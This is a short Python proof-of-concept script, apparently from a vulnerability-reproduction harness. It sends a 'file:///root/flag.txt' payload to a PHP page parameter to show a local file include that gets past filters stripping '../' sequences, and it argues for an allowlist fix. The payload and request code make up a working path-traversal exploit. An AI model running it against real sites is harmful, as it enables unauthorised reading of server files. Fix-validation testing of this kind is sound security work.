"""Variant (class: path traversal / local file include, CWE-22/184).

Same sink and entry point, reached through the ``file://`` stream wrapper with an absolute path.
It contains no ``../`` sequence, so neither the upstream single-pass filter nor a recursive
blocklist bad fix alters it, and ``include()`` reads the flag file through the wrapper. It is a
second technique that a ``../``-scrubbing filter cannot stop, confirming the fix must constrain the
include target (a root-cause allowlist), not the input characters.

Contract: as ``poc_target.py``.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# file:// wrapper, absolute path: no "../" for any str_replace filter to catch.
PAYLOAD = "file:///root/flag.txt"

url = base + "/index.php?page=" + urllib.parse.quote(PAYLOAD, safe="")
try:
    body = urllib.request.urlopen(url, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
